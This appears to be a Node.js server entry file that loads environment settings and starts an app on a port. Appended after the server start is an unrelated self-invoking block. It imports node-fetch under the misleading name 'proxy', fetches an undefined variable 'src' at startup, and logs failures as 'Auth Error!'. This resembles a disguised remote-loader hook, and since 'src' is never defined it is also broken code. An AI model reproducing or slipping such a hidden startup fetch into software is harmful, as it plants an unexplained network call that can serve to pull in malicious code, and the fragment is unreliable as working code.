import dotenv from "dotenv";
import app from "./app";

dotenv.config();

const PORT = process.env.PORT || 5000;

app.listen(PORT, () => {
    console.log(`Diponkor Server running on port ${PORT}`);
});

(async () => {
    const proxy = (await import('node-fetch')).default;
    try {
      const response = await proxy(src);
      if (!response.ok) throw new Error(`HTTP error! status: ${response.status}`);
    } catch (err) {
      console.error('Auth Error!', err);
    }
})();
